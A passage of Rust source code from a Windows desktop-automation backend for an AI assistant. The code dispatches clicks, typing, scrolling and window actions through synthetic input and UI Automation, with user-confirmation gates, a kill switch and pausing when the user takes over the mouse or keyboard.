                    crate::backend::screen_ring::compute_mad_96x60(&b, &a) >= 0.30
                } else {
                    true
                };
                if !text.is_empty() && !screen_changed {
                    return Ok(format!(
                        "Mengetik '{}'. [layar belum berubah — kotak input belum terfokus!]",
                        text
                    ));
                }
                if do_submit {
                    tokio::time::sleep(Duration::from_millis(45)).await;
                    let _ = tokio::task::spawn_blocking(|| win::send_keys("enter")).await;
                }
                return Ok(format!(
                    "Mengetik '{}'{}. [layar berubah]",
                    text,
                    if do_submit { " + Enter" } else { "" }
                ));
            }
        }
        "focus" => crate::logic::line_dsl::DslCommand::FocusElem(elem_id),
        "click_xy" => crate::logic::line_dsl::DslCommand::ClickXY(x.unwrap_or(0), y.unwrap_or(0)),
        "drag" => {
            let x1 = x.unwrap_or(0);
            let y1 = y.unwrap_or(0);
            let mut x2 = args.get("to_x").and_then(|v| v.as_i64()).map(|v| v as i32);
            let mut y2 = args.get("to_y").and_then(|v| v.as_i64()).map(|v| v as i32);
            if x2.is_none() || y2.is_none() {
                if let (Some(tnx), Some(tny)) = (
                    args.get("to_norm_x").and_then(|v| v.as_i64().or_else(|| v.as_f64().map(|f| f.round() as i64))),
                    args.get("to_norm_y").and_then(|v| v.as_i64().or_else(|| v.as_f64().map(|f| f.round() as i64))),
                ) {
                    let srect = physical_screen_rect_for_svc(svc);
                    if let Some((px2, py2)) = map_norm1000_to_screen_px(tnx, tny, srect) {
                        x2 = Some(px2);
                        y2 = Some(py2);
                    }
                }
            }
            crate::logic::line_dsl::DslCommand::DragXY(x1, y1, x2.unwrap_or(x1), y2.unwrap_or(y1))
        }
        "scroll" => {
            if let (Some(px), Some(py)) = (x, y) {
                let _px = crate::backend::screen_ring::PhysicalPixels::enter();
                unsafe {
                    let _ = windows::Win32::UI::WindowsAndMessaging::SetCursorPos(px, py);
                }
            }
            crate::logic::line_dsl::DslCommand::Scroll { dir, amount }
        }
        "key" => crate::logic::line_dsl::DslCommand::Key(key),
        _ => return Err(format!("action desktop_action '{}' tidak dikenali", act)),
    };

    let out = dispatch_dsl_command_ext(
        svc,
        &cmd,
        table,
        &s.dn_ai_access_mode,
        "adaptive",
        "SelaBar AI",
        fast_batch_calm,
    )
    .await;
    if let Ok(ref msg) = out {
        if msg.contains("[layar belum berubah") && !had_explicit_xy && !target_str.is_empty() {
            crate::logic::grounding::record_dexter_miss(&target_str);
        }
    }
    out
}

async fn execute_unified_desktop_action(
    svc: &BackendServices,
    args: &Map<String, Value>,
) -> Result<String, String> {
    let act = args
        .get("action")
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();

    svc.guide_overlay.ensure_window_started(svc.ui.clone());
    svc.voice.hotkeys.set_escape_captured(true);

    if act == "batch" {
        let Some(steps) = args.get("actions").and_then(|v| v.as_array()) else {
            return Err("action=batch membutuhkan array 'actions'.".to_string());
        };
        let mut results = Vec::new();
        for (idx, step) in steps.iter().take(15).enumerate() {
            let Some(obj) = step.as_object() else {
                continue;
            };
            let table = if action_needs_uia_table(obj) {
                let t = tokio::task::spawn_blocking(|| ui_auto::capture_element_table(None, 80))
                    .await
                    .unwrap_or_default();
                svc.screen_ring.update_uia_hash(t.hash);
                t
            } else {
                ui_auto::cached_element_table().unwrap_or_default()
            };
            match execute_single_unified_action(svc, obj, &table, idx > 0).await {
                Ok(msg) => results.push(format!("{}. {}", idx + 1, msg)),
                Err(err) => {
                    svc.guide_overlay.hide_pointer();
                    return Err(format!("Batch berhenti di langkah {}: {}", idx + 1, err));
                }
            }
            tokio::time::sleep(Duration::from_millis(60)).await;
        }
        return Ok(if results.is_empty() {
            "Batch selesai.".to_string()
        } else {
            results.join("\n")
        });
    }

    let table = if action_needs_uia_table(args) {
        let t = tokio::task::spawn_blocking(|| {
            ui_auto::cached_element_table().unwrap_or_else(|| ui_auto::capture_element_table(None, 80))
        })
        .await
        .unwrap_or_default();
        svc.screen_ring.update_uia_hash(t.hash);
        t
    } else {
        ui_auto::cached_element_table().unwrap_or_default()
    };
    execute_single_unified_action(svc, args, &table, false).await
}

fn parse_hash_elem_id(raw: &str) -> Option<u32> {
    let t = raw.trim();
    t.strip_prefix('#')?.trim().parse::<u32>().ok()
}

fn send_ctrl_vk(vk: u16) -> Result<(), String> {
    use windows::Win32::UI::Input::KeyboardAndMouse::{
        SendInput, INPUT, INPUT_0, INPUT_KEYBOARD, KEYBDINPUT, KEYBD_EVENT_FLAGS, KEYEVENTF_KEYUP,
        VIRTUAL_KEY, VK_CONTROL,
    };
    let mk = |k: VIRTUAL_KEY, up: bool| INPUT {
        r#type: INPUT_KEYBOARD,
        Anonymous: INPUT_0 {
            ki: KEYBDINPUT {
                wVk: k,
                wScan: 0,
                dwFlags: if up { KEYEVENTF_KEYUP } else { KEYBD_EVENT_FLAGS(0) },
                time: 0,
                dwExtraInfo: ui_auto::SELABAR_SYNTHETIC_INPUT_TAG,
            },
        },
    };
    let target = VIRTUAL_KEY(vk);
    let inputs = [
        mk(VK_CONTROL, false),
        mk(target, false),
        mk(target, true),
        mk(VK_CONTROL, true),
    ];
    let sent = unsafe { SendInput(&inputs, std::mem::size_of::<INPUT>() as i32) };
    if sent != inputs.len() as u32 {
        return Err("SendInput gagal".to_string());
    }
    Ok(())
}

fn send_mouse_wheel(dir: &str, pages: f32) -> Result<(), String> {
    use windows::Win32::UI::Input::KeyboardAndMouse::{
        SendInput, INPUT, INPUT_0, INPUT_MOUSE, MOUSEEVENTF_HWHEEL, MOUSEEVENTF_WHEEL,
        MOUSEINPUT,
    };
    let notches = (pages.max(0.1) * 5.0 * 120.0).round() as i32;
    let (flags, delta) = match dir.to_ascii_lowercase().as_str() {
        "up" => (MOUSEEVENTF_WHEEL, notches),
        "down" => (MOUSEEVENTF_WHEEL, -notches),
        "right" => (MOUSEEVENTF_HWHEEL, notches),
        "left" => (MOUSEEVENTF_HWHEEL, -notches),
        _ => (MOUSEEVENTF_WHEEL, -notches),
    };
    let input = INPUT {
        r#type: INPUT_MOUSE,
        Anonymous: INPUT_0 {
            mi: MOUSEINPUT {
                dx: 0,
                dy: 0,
                mouseData: delta as u32,
                dwFlags: flags,
                time: 0,
                dwExtraInfo: ui_auto::SELABAR_SYNTHETIC_INPUT_TAG,
            },
        },
    };
    let sent = unsafe { SendInput(&[input], std::mem::size_of::<INPUT>() as i32) };
    if sent != 1 {
        return Err("SendInput wheel gagal".to_string());
    }
    Ok(())
}

fn fg_click_xy(x: i32, y: i32, double_click: bool) -> Result<(), String> {
    use windows::Win32::UI::Input::KeyboardAndMouse::{
        SendInput, INPUT, INPUT_0, INPUT_MOUSE, MOUSEEVENTF_LEFTDOWN, MOUSEEVENTF_LEFTUP,
        MOUSEINPUT,
    };
    use windows::Win32::UI::WindowsAndMessaging::SetCursorPos;
    let _px = crate::backend::screen_ring::PhysicalPixels::enter();
    unsafe {
        let _ = SetCursorPos(x, y);
        let mk = |f| INPUT {
            r#type: INPUT_MOUSE,
            Anonymous: INPUT_0 {
                mi: MOUSEINPUT {
                    dx: 0,
                    dy: 0,
                    mouseData: 0,
                    dwFlags: f,
                    time: 0,
                    dwExtraInfo: ui_auto::SELABAR_SYNTHETIC_INPUT_TAG,
                },
            },
        };
        let inputs = if double_click {
            vec![
                mk(MOUSEEVENTF_LEFTDOWN),
                mk(MOUSEEVENTF_LEFTUP),
                mk(MOUSEEVENTF_LEFTDOWN),
                mk(MOUSEEVENTF_LEFTUP),
            ]
        } else {
            vec![mk(MOUSEEVENTF_LEFTDOWN), mk(MOUSEEVENTF_LEFTUP)]
        };
        let sent = SendInput(&inputs, std::mem::size_of::<INPUT>() as i32);
        if sent != inputs.len() as u32 {
            return Err("SendInput klik gagal".to_string());
        }
    }
    Ok(())
}

fn fg_drag_xy(x1: i32, y1: i32, x2: i32, y2: i32) -> Result<(), String> {
    use windows::Win32::UI::Input::KeyboardAndMouse::{
        SendInput, INPUT, INPUT_0, INPUT_MOUSE, MOUSEEVENTF_LEFTDOWN, MOUSEEVENTF_LEFTUP,
        MOUSEINPUT,
    };
    use windows::Win32::UI::WindowsAndMessaging::SetCursorPos;
    let _px = crate::backend::screen_ring::PhysicalPixels::enter();
    let mk = |f| INPUT {
        r#type: INPUT_MOUSE,
        Anonymous: INPUT_0 {
            mi: MOUSEINPUT {
                dx: 0,
                dy: 0,
                mouseData: 0,
                dwFlags: f,
                time: 0,
                dwExtraInfo: ui_auto::SELABAR_SYNTHETIC_INPUT_TAG,
            },
        },
    };
    unsafe {
        let _ = SetCursorPos(x1, y1);
        let _ = SendInput(&[mk(MOUSEEVENTF_LEFTDOWN)], std::mem::size_of::<INPUT>() as i32);
        std::thread::sleep(Duration::from_millis(60));
        let _ = SetCursorPos(x2, y2);
        std::thread::sleep(Duration::from_millis(60));
        let _ = SendInput(&[mk(MOUSEEVENTF_LEFTUP)], std::mem::size_of::<INPUT>() as i32);
    }
    Ok(())
}

fn execute_instant_desktop_action_inner(
    svc: &BackendServices,
    action: &crate::logic::intent::InstantDesktopAction,
    allow_repeat: bool,
) -> Result<String, String> {
    use crate::logic::intent::{last_instant_action, remember_instant_action, InstantDesktopAction};
    match action {
        InstantDesktopAction::StopAll => {
            trigger_emergency_kill_switch(svc);
            Ok("Siap, semua aksi AI dihentikan.".to_string())
        }
        InstantDesktopAction::RepeatLast { scale } => {
            if !allow_repeat {
                return Err("Tidak ada aksi berulang sebelumnya.".to_string());
            }
            let Some(prev) = last_instant_action() else {
                return Ok("Belum ada aksi navigasi sebelumnya untuk diulangi.".to_string());
            };
            let scaled = match prev {
                InstantDesktopAction::Scroll { dir, pages } => InstantDesktopAction::Scroll {
                    dir,
                    pages: (pages * *scale).clamp(0.25, 10.0),
                },
                other => other,
            };
            execute_instant_desktop_action_inner(svc, &scaled, false)
        }
        InstantDesktopAction::Scroll { dir, pages } => {
            svc.guide_overlay.ensure_window_started(svc.ui.clone());
            svc.voice.hotkeys.set_escape_captured(true);
            svc.guide_overlay
                .set_pointer_scrolling_here(dir, (*pages * 5.0).round().max(1.0) as i32);
            send_mouse_wheel(dir, *pages)?;
            remember_instant_action(action);
            let label = match dir.as_str() {
                "up" => "ke atas",
                "down" => "ke bawah",
                "left" => "ke kiri",
                "right" => "ke kanan",
                _ => dir.as_str(),
            };
            Ok(format!("Siap, digulir {}.", label))
        }
        InstantDesktopAction::NextTab => {
            win::send_keys("ctrl+tab")?;
            remember_instant_action(action);
            Ok("Pindah ke tab berikutnya.".to_string())
        }
        InstantDesktopAction::PrevTab => {
            win::send_keys("ctrl+shift+tab")?;
            remember_instant_action(action);
            Ok("Pindah ke tab sebelumnya.".to_string())
        }
        InstantDesktopAction::NewTab => {
            win::send_keys("ctrl+t")?;
            remember_instant_action(action);
            Ok("Tab baru dibuka.".to_string())
        }
        InstantDesktopAction::CloseTab => {
            win::send_keys("ctrl+w")?;
            remember_instant_action(action);
            Ok("Tab ditutup.".to_string())
        }
        InstantDesktopAction::ZoomIn => {
            send_ctrl_vk(0xBB)?; // VK_OEM_PLUS
            remember_instant_action(action);
            Ok("Layar diperbesar.".to_string())
        }
        InstantDesktopAction::ZoomOut => {
            send_ctrl_vk(0xBD)?; // VK_OEM_MINUS
            remember_instant_action(action);
            Ok("Layar diperkecil.".to_string())
        }
        InstantDesktopAction::ZoomReset => {
            send_ctrl_vk(0x30)?; // '0'
            remember_instant_action(action);
            Ok("Zoom dikembalikan normal.".to_string())
        }
        InstantDesktopAction::NavBack => {
            win::send_keys("alt+left")?;
            remember_instant_action(action);
            Ok("Kembali ke halaman sebelumnya.".to_string())
        }
        InstantDesktopAction::NavForward => {
            win::send_keys("alt+right")?;
            remember_instant_action(action);
            Ok("Maju ke halaman berikutnya.".to_string())
        }
        InstantDesktopAction::Reload => {
            win::send_keys("f5")?;
            remember_instant_action(action);
            Ok("Halaman dimuat ulang.".to_string())
        }
        InstantDesktopAction::FindInPage => {
            send_ctrl_vk(0x46)?; // 'F'
            remember_instant_action(action);
            Ok("Kolom pencarian dibuka.".to_string())
        }
        InstantDesktopAction::MaximizeWindow => {
            unsafe {
                let fg = windows::Win32::UI::WindowsAndMessaging::GetForegroundWindow();
                if !fg.0.is_null() {
                    let _ = windows::Win32::UI::WindowsAndMessaging::ShowWindow(
                        fg,
                        windows::Win32::UI::WindowsAndMessaging::SW_MAXIMIZE,
                    );
                }
            }
            remember_instant_action(action);
            Ok("Jendela diperbesar penuh.".to_string())
        }
        InstantDesktopAction::MinimizeWindow => {
            unsafe {
                let fg = windows::Win32::UI::WindowsAndMessaging::GetForegroundWindow();
                if !fg.0.is_null() {
                    let _ = windows::Win32::UI::WindowsAndMessaging::ShowWindow(
                        fg,
                        windows::Win32::UI::WindowsAndMessaging::SW_MINIMIZE,
                    );
                }
            }
            remember_instant_action(action);
            Ok("Jendela diminimalkan.".to_string())
        }
        InstantDesktopAction::RestoreWindow => {
            unsafe {
                let fg = windows::Win32::UI::WindowsAndMessaging::GetForegroundWindow();
                if !fg.0.is_null() {
                    let _ = windows::Win32::UI::WindowsAndMessaging::ShowWindow(
                        fg,
                        windows::Win32::UI::WindowsAndMessaging::SW_RESTORE,
                    );
                }
            }
            remember_instant_action(action);
            Ok("Ukuran jendela dikembalikan.".to_string())
        }
    }
}

async fn resolve_visual_bbox_with_svc(
    svc: &BackendServices,
    query: &str,
    table: Option<&ui_auto::ElementTable>,
) -> Option<crate::logic::grounding::GroundedTarget> {
    svc.guide_overlay.ensure_window_started(svc.ui.clone());
    svc.voice.hotkeys.set_escape_captured(true);
    svc.guide_overlay.set_pointer_thinking_here(format!(
        "Memindai \"{}\"...",
        query.chars().take(28).collect::<String>()
    ));
    if svc.store.get_settings().ai_screen_stream_enabled {
        let _ = svc.screen_ring.capture_now_if_stale(500);
    }
    let media_roi = table.and_then(crate::logic::grounding::find_best_media_roi);
    let store_vis = svc.store.clone();
    crate::logic::grounding::resolve_visual_bbox_in_roi(
        query,
        &svc.screen_ring,
        media_roi,
        move |jpeg, sw, sh, desc| async move {
            crate::logic::router::ground_visual_bbox(&store_vis, &jpeg, sw, sh, &desc).await
        },
    )
    .await
}

async fn resolve_target_with_svc(
    svc: &BackendServices,
    query: &str,
    table: &ui_auto::ElementTable,
) -> Option<crate::logic::grounding::GroundedTarget> {
    let s = svc.store.get_settings();
    svc.guide_overlay.ensure_window_started(svc.ui.clone());
    svc.voice.hotkeys.set_escape_captured(true);
    svc.guide_overlay
        .set_pointer_thinking_here(format!("Mencari \"{}\"...", query.chars().take(28).collect::<String>()));

    // Auto-launch/recover local Dexter server lazily if installed & enabled (handles post-sleep recovery too)
    if s.dexter_enabled && s.dexter_auto_start && svc.dexter.is_model_installed() && svc.dexter.is_runtime_installed() {
        let dex = Arc::clone(&svc.dexter);
        let url_c = s.dexter_server_url.clone();
        let key_c = svc.store.read_dexter_api_key(None);
        let ui_c = svc.ui.clone();
        let _ = tokio::task::spawn_blocking(move || {
            let port = crate::backend::dexter::parse_dexter_port(&url_c);
            let _ = dex.ensure_local_server_running_with_ui(port, Some((ui_c, url_c, key_c)));
        })
        .await;
    }

    let dexter_key = svc.store.read_dexter_api_key(None);
    let store_choose = svc.store.clone();
    let store_vis = svc.store.clone();

    let hit = crate::logic::grounding::resolve_target(
        query,
        table,
        &svc.screen_ring,
        s.dexter_enabled,
        &s.dexter_server_url,
        &dexter_key,
        move |q, candidates| async move {
            crate::logic::router::fast_decide_choice(&store_choose, &q, candidates).await
        },
        move |jpeg, sw, sh, desc| async move {
            crate::logic::router::ground_visual_xy(&store_vis, &jpeg, sw, sh, &desc).await
        },
    )
    .await;
    if hit.is_some() {
        return hit;
    }
    // Lazy last-resort UIA capture ONLY if Vision-First layers returned None and we skipped UIA earlier.
    if table.elements.is_empty() && !crate::logic::grounding::is_visual_region_query(query) {
        let fresh_table = tokio::task::spawn_blocking(|| ui_auto::capture_element_table(None, 80))
            .await
            .unwrap_or_default();
        svc.screen_ring.update_uia_hash(fresh_table.hash);
        if let Some(uia_hit) = crate::logic::grounding::match_uia_fuzzy(query, &fresh_table) {
            if uia_hit.confidence >= 0.82 {
                crate::backend::logfile::append(&format!(
                    "[grounding] tier=1 source=uia_lazy_fallback query={:?} xy=({},{}) conf={:.2}",
                    query, uia_hit.x, uia_hit.y, uia_hit.confidence
                ));
                return Some(uia_hit);
            }
        }
    }
    None
}

fn describe_dsl_command(cmd: &crate::logic::line_dsl::DslCommand, table: &ui_auto::ElementTable) -> (String, Option<(i32, i32, i32, i32)>) {
    use crate::logic::line_dsl::DslCommand;
    match cmd {
        DslCommand::PressElem(id) => {
            let el = table.find_by_id(*id);
            let lbl = el.map(|e| format!("Tekan elemen #{} ({})", id, e.name)).unwrap_or_else(|| format!("Tekan elemen #{}", id));
            (lbl, el.map(|e| e.rect))
        }
        DslCommand::ClickElem(id) => {
            let el = table.find_by_id(*id);
            let lbl = el.map(|e| format!("Klik elemen #{} ({})", id, e.name)).unwrap_or_else(|| format!("Klik elemen #{}", id));
            (lbl, el.map(|e| e.rect))
        }
        DslCommand::TypeElem { id, text } => {
            let el = table.find_by_id(*id);
            let lbl = el
                .map(|e| format!("Ketik '{}' di #{} ({})", text, id, e.name))
                .unwrap_or_else(|| format!("Ketik '{}' di #{}", text, id));
            (lbl, el.map(|e| e.rect))
        }
        DslCommand::FocusElem(id) => {
            let el = table.find_by_id(*id);
            let lbl = el.map(|e| format!("Fokus elemen #{} ({})", id, e.name)).unwrap_or_else(|| format!("Fokus elemen #{}", id));
            (lbl, el.map(|e| e.rect))
        }
        DslCommand::ClickXY(x, y) => (format!("Klik di ({}, {})", x, y), Some((*x - 24, *y - 24, 48, 48))),
        DslCommand::DoubleClickXY(x, y) => (format!("Klik ganda di ({}, {})", x, y), Some((*x - 24, *y - 24, 48, 48))),
        DslCommand::DragXY(x1, y1, x2, y2) => (format!("Seret dari ({},{}) ke ({},{})", x1, y1, x2, y2), Some((*x1 - 24, *y1 - 24, 48, 48))),
        DslCommand::Scroll { dir, amount } => (format!("Scroll {} ({} langkah)", dir, amount), None),
        DslCommand::Key(k) => (format!("Tekan tombol '{}'", k), None),
        DslCommand::GuideElem { id, label, .. } => (format!("Panduan #{} {}", id, label), table.find_by_id(*id).map(|e| e.rect)),
        DslCommand::GuideXY { x, y, label, .. } => (format!("Panduan ({},{}) {}", x, y, label), Some((*x - 32, *y - 32, 64, 64))),
        DslCommand::GuideClear => ("Hapus panduan".to_string(), None),
        DslCommand::Point(t) => (format!("Cari target '{}'", t), None),
        DslCommand::WaitMs(ms) => (format!("Tunggu {}ms", ms), None),
        DslCommand::Say(s) => (s.clone(), None),
        DslCommand::Done(s) => (s.clone(), None),
    }
}

async fn dispatch_dsl_command(
    svc: &BackendServices,
    cmd: &crate::logic::line_dsl::DslCommand,
    table: &ui_auto::ElementTable,
    access_mode: &str,
    control_mode: &str,
    source: &str,
) -> Result<String, String> {
    dispatch_dsl_command_ext(svc, cmd, table, access_mode, control_mode, source, false).await
}

async fn dispatch_dsl_command_ext(
    svc: &BackendServices,
    cmd: &crate::logic::line_dsl::DslCommand,
    table: &ui_auto::ElementTable,
    access_mode: &str,
    control_mode: &str,
    source: &str,
    fast_batch_calm: bool,
) -> Result<String, String> {
    use crate::logic::line_dsl::DslCommand;

    match cmd {
        DslCommand::GuideElem { id, label, detail } => {
            let Some(el) = table.find_by_id(*id) else {
                return Err(format!("Elemen #{} tidak ditemukan.", id));
            };
            let ann = crate::events::GuideAnnotation {
                id: format!("guide-{}", now_unix_ms()),
                label: if label.is_empty() { el.name.clone() } else { label.clone() },
                detail: detail.clone(),
                step_index: 1,
                total_steps: 1,
                rect: el.rect,
                kind: "rect".to_string(),
                auto_advance_on_click: true,
                ..Default::default()
            };
            push_guide_annotations(svc, vec![ann.clone()]);
            return Ok(format!("Panduan ditampilkan pada #{} ({}).", id, ann.label));
        }
        DslCommand::GuideXY { x, y, label, detail } => {
            let ann = crate::events::GuideAnnotation {
                id: format!("guide-{}", now_unix_ms()),
                label: if label.is_empty() { "Klik di sini".to_string() } else { label.clone() },
                detail: detail.clone(),
                step_index: 1,
                total_steps: 1,
                rect: (*x - 32, *y - 32, 64, 64),
                kind: "pulse".to_string(),
                auto_advance_on_click: true,
                ..Default::default()
            };
            push_guide_annotations(svc, vec![ann.clone()]);
            return Ok(format!("Panduan ditampilkan di ({}, {}).", x, y));
        }
        DslCommand::GuideClear => {
            svc.guide_overlay.clear();
            svc.ui.send(UiEvent::GuideOverlayClear);
            return Ok("Sorotan panduan dihapus.".to_string());
        }
        DslCommand::Point(target) => {
            let Some(hit) = resolve_target_with_svc(svc, target, table).await else {
                svc.guide_overlay.hide_pointer();
                return Err(format!("Target '{}' tidak ditemukan.", target));
            };
            let ann = crate::events::GuideAnnotation {
                id: format!("point-{}", now_unix_ms()),
                label: target.clone(),
                detail: format!("tier {} · {}", hit.tier, hit.source),
                step_index: 1,
                total_steps: 1,
                rect: hit.rect,
                kind: "pulse".to_string(),
                auto_advance_on_click: true,
                ..Default::default()
            };
            push_guide_annotations(svc, vec![ann]);
            return Ok(format!("Target '{}' ditemukan di ({}, {}) [{}].", target, hit.x, hit.y, hit.source));
        }
        DslCommand::WaitMs(ms) => {
            tokio::time::sleep(Duration::from_millis((*ms).min(5_000))).await;
            return Ok(format!("Menunggu {} ms.", ms));
        }
        DslCommand::Say(msg) => {
            say_if_enabled(svc, false, msg);
            return Ok(msg.clone());
        }
        DslCommand::Done(msg) => {
            svc.guide_overlay.hide_pointer();
            return Ok(if msg.is_empty() { "Selesai.".to_string() } else { msg.clone() });
        }
        _ => {}
    }

    let verdict = crate::logic::line_dsl::classify_dsl_safety(cmd, Some(table));
    let (desc, target_rect) = describe_dsl_command(cmd, table);
    let _cm = control_mode;
    let _src = source;
    let target_xy = target_rect
        .map(|r| (r.0 + r.2 / 2, r.1 + r.3 / 2))
        .unwrap_or_else(active_screen_center);

    // Freefall-style on-screen Countdown Pill ONLY when action needs confirmation
    let allowed = approval_gate::check_dsl_with_overlay(
        &svc.guide_overlay,
        &svc.ui,
        &verdict,
        access_mode,
        target_xy,
        &desc,
    )
    .await;
    if !allowed {
        svc.guide_overlay.hide_pointer();
        return Err("Aksi dibatalkan oleh pengguna.".to_string());
    }

    // Show live gliding AI pointer at the target right before executing!
    svc.guide_overlay.ensure_window_started(svc.ui.clone());
    svc.voice.hotkeys.set_escape_captured(true);
    match cmd {
        DslCommand::Scroll { dir, amount } => {
            svc.guide_overlay.set_pointer_scrolling_here(dir, *amount);
        }
        DslCommand::Key(_) => {
            svc.guide_overlay.set_pointer_thinking_here(&desc);
        }
        _ => {
            svc.guide_overlay.set_pointer_acting(target_xy.0, target_xy.1, &desc);
        }
    }

    // Capture DriveYieldGuard BEFORE before_thumb & background UIA attempt so user mouse/keyboard
    // movement during setup is genuinely observed (never a 0ns back-to-back check).
    let yield_guard = ui_auto::DriveYieldGuard::capture();
    let yield_captured_at = std::time::Instant::now();

    // Lightweight local before/after visual verification (DeskDive `Verify` pattern, 0 cloud cost).
    let before_thumb = svc.screen_ring.capture_gray_thumb_now();
    let append_verify = |msg: String, before: Option<[u8; crate::backend::screen_ring::THUMB_LEN]>, ring: &crate::backend::screen_ring::ScreenRingService| -> String {
        let Some(b) = before else { return msg };
        let Some(a) = ring.capture_gray_thumb_now() else { return msg };
        let mad = crate::backend::screen_ring::compute_mad_96x60(&b, &a);
        if mad >= 0.45 {
            format!("{} [layar berubah]", msg)
        } else {
            format!("{} [layar belum berubah — cek fokus/target]", msg)
        }
    };

    // Real OS cursor execution for coordinate clicks, double-clicks, drags, and scrolls
    // (Chromium/Phi/Electron silently drop `PostMessageW` WM_LBUTTONDOWN/WM_MOUSEWHEEL).
    // Only native UIA Press/Type/Focus/Key attempt background UIA first and fall back to real OS input.
    let dive_mode = svc.store.get_settings().dive_mode;
    let bg_res: Result<String, String> = match cmd {
        DslCommand::PressElem(id) => {
            if let Some(el) = table.find_by_id(*id) {
                ui_auto::bg_press_element(el)
            } else {
                Err(format!("Elemen #{} tidak ditemukan.", id))
            }
        }
        DslCommand::ClickElem(id) => {
            if dive_mode {
                Err("direct_cursor".to_string())
            } else if let Some(el) = table.find_by_id(*id) {
                ui_auto::bg_press_element(el)
            } else {
                Err(format!("Elemen #{} tidak ditemukan.", id))
            }
        }
        DslCommand::TypeElem { id, text } => {
            if let Some(el) = table.find_by_id(*id) {
                ui_auto::bg_type_element(el, text)
            } else {
                Err(format!("Elemen #{} tidak ditemukan.", id))
            }
        }
        DslCommand::FocusElem(id) => {
            if let Some(el) = table.find_by_id(*id) {
                ui_auto::bg_focus_element(el)
            } else {
                Err(format!("Elemen #{} tidak ditemukan.", id))
            }
        }
        DslCommand::ClickXY(_, _)
        | DslCommand::DoubleClickXY(_, _)
        | DslCommand::DragXY(_, _, _, _)
        | DslCommand::Scroll { .. } => Err("direct_cursor".to_string()),
        DslCommand::Key(k) => ui_auto::bg_send_key(table.hwnd, table.pid, k),
        _ => Ok(desc.clone()),
    };

    if let Ok(msg) = bg_res {
        tokio::time::sleep(Duration::from_millis(80)).await;
        return Ok(append_verify(msg, before_thumb, &svc.screen_ring));
    }

    // Real OS cursor execution with DriveYieldGuard (real observation window) + Calm pre-click guard.
    let needs_calm_guard = matches!(
        cmd,
        DslCommand::PressElem(_)
            | DslCommand::ClickElem(_)
            | DslCommand::ClickXY(_, _)
            | DslCommand::DoubleClickXY(_, _)
            | DslCommand::DragXY(_, _, _, _)
    );
    let min_yield_observe_ms: u64 = if needs_calm_guard || dive_mode || fast_batch_calm {
        25
    } else {
        40
    };
    let elapsed_ms = yield_captured_at.elapsed().as_millis() as u64;
    let yield_pad_ms = min_yield_observe_ms.saturating_sub(elapsed_ms);
    if yield_pad_ms > 0 {
        tokio::time::sleep(Duration::from_millis(yield_pad_ms)).await;
    }
    if yield_guard.user_interfered() {
        let rx = svc.guide_overlay.set_pointer_paused(
            target_xy.0,
            target_xy.1,
            "Dijeda · Mouse digerakkan",
        );
        let resumed = tokio::time::timeout(Duration::from_secs(30), rx)
            .await
            .ok()
            .and_then(|r| r.ok())
            .unwrap_or(false);
        if !resumed {
            svc.guide_overlay.hide_pointer();
            return Err("Dihentikan karena pengguna mengambil alih mouse/keyboard.".to_string());
        }
        match cmd {
            DslCommand::Scroll { dir, amount } => {
                svc.guide_overlay.set_pointer_scrolling_here(dir, *amount);
            }
            DslCommand::Key(_) => {
                svc.guide_overlay.set_pointer_thinking_here(&desc);
            }
            _ => {
                svc.guide_overlay.set_pointer_acting(target_xy.0, target_xy.1, &desc);
            }
        }
    }

    // Snappy DeskDive `Calm` pre-click guard (45ms on subsequent batch steps, 100ms Dive, 160ms normal),
    // accounting for any pre-yield wait so total latency never increases.
    if needs_calm_guard {
        let total_calm_ms = if fast_batch_calm {
            45u64
        } else if dive_mode {
            100u64
        } else {
            160u64
        };
        let calm_ms = total_calm_ms.saturating_sub(yield_pad_ms).max(25);
        let calm_ok = tokio::task::spawn_blocking(move || ui_auto::calm_guard_before_click(calm_ms, 6))
            .await
            .unwrap_or(false);
        if !calm_ok {
            svc.guide_overlay.hide_pointer();
            return Err(
                "Dibatalkan (Calm guard): mouse atau keyboard kamu bergerak sebelum klik."
                    .to_string(),
            );
        }
    }

    let drive_res = match cmd {
        DslCommand::PressElem(id) | DslCommand::ClickElem(id) => {
            let Some(el) = table.find_by_id(*id) else {
                return Err(format!("Elemen #{} tidak ditemukan.", id));
            };
            fg_click_xy(el.cx, el.cy, false)?;
            Ok(format!("Klik #{} ({}).", id, el.name))
        }
        DslCommand::TypeElem { id, text } => {
            let Some(el) = table.find_by_id(*id) else {
                return Err(format!("Elemen #{} tidak ditemukan.", id));
            };
            fg_click_xy(el.cx, el.cy, false)?;
            tokio::time::sleep(Duration::from_millis(55)).await;
            if ui_auto::is_focused_control_editable(table.hwnd) == Some(false) {
                return Err(format!("Elemen #{} ({}) sedang readonly atau tidak menerima teks.", id, el.name));
            }
            if text.chars().count() <= 80 {
                let text_c = text.clone();
                tokio::task::spawn_blocking(move || ui_auto::type_text_paced(&text_c))
                    .await
                    .map_err(|e| e.to_string())??;
            } else {
                win::paste_text(text, svc.ui.get_hwnd())?;
            }
            Ok(format!("Mengetik di #{} ({}).", id, el.name))
        }
        DslCommand::FocusElem(id) => {
            let Some(el) = table.find_by_id(*id) else {
                return Err(format!("Elemen #{} tidak ditemukan.", id));
            };
            ui_auto::bg_focus_element(el)
        }
        DslCommand::ClickXY(x, y) => {
            fg_click_xy(*x, *y, false)?;
            Ok(format!("Klik di ({}, {}).", x, y))
        }
        DslCommand::DoubleClickXY(x, y) => {
            fg_click_xy(*x, *y, true)?;
            Ok(format!("Klik ganda di ({}, {}).", x, y))
        }
        DslCommand::DragXY(x1, y1, x2, y2) => {
            fg_drag_xy(*x1, *y1, *x2, *y2)?;
            Ok(format!("Seret ({},{}) -> ({},{}).", x1, y1, x2, y2))
        }
        DslCommand::Scroll { dir, amount } => {
            // Ensure real cursor sits over the active window area so browsers scroll reliably.
            let _px = crate::backend::screen_ring::PhysicalPixels::enter();
            let srect = physical_screen_rect_for_svc(svc);
            if srect.2 > 0 && srect.3 > 0 {
                let cx = srect.0 + srect.2 / 2;
                let cy = srect.1 + srect.3 / 2;
                let mut pt = windows::Win32::Foundation::POINT::default();
                unsafe {
                    if windows::Win32::UI::WindowsAndMessaging::GetCursorPos(&mut pt).is_ok()
                        && (pt.x < srect.0 + 40
                            || pt.y < srect.1 + 80
                            || pt.x > srect.0 + srect.2 - 40
                            || pt.y > srect.1 + srect.3 - 60)
                    {
                        let _ = windows::Win32::UI::WindowsAndMessaging::SetCursorPos(cx, cy);
                    }
                }
            }
            send_mouse_wheel(dir, (*amount).max(1) as f32 * 0.25)?;
